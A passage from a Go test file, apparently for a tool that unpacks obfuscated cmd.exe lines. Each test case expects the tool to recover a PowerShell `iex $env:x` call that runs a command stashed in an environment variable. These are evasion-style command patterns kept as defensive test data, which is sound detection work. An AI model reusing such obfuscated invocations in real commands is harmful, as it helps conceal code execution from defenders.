		`(foo& cd %TEMP%& foo)&& ` + set + `& ` + run, `start cd %TEMP%&& ` + set + `& ` + run,
		set + `& call cls.bat& ` + run, set + `& call a\cd& ` + run, set + `& title.cmd& ` + run, set + `& call modes& ` + run,
	} {
		if r, ok := Open(`cmd /c "`+line+`"`, ps.DefaultBudget()); !ok || r.Kind != "cmd" || !slices.Equal(r.Scripts, list{`iex $env:x`}) {
			t.Errorf("Open(%q): %v %q %q", line, ok, r.Kind, r.Scripts)
		}
	}
}
